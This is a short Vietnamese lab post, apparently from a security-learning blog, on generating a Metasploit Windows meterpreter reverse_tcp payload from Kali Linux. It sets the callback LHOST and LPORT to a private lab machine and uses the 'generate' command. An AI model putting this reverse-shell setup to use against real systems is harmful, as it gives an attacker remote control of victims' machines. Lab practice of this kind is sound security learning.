---
title: "LAB C2 - Cách khởi tạo shell code tấn công"
date: 2021-06-16
categories: 
  - "legal-hacking"
---

Khởi chạy shell trên kali-linux:

Mở terminal quyền root:

- msfdb init
- msconsole

msf6 > use /payload/windows/meterpreter/reverse\_tcp

- set LHOST 10.0.2.4 (ip máy kali-linux)
- set LPORT 4445 (port trả về máy kali-linux)

![](images/image-43.png)

- show options (xem các cấu hình)
- có 2 lệnh dùng kiểm tra shell  “run” và “generate”
- ở đây ta dùng “generate” kết quả như hình dưới.

Như vậy chúng ta đã khai chạy được shell meta

![](images/image-44.png)
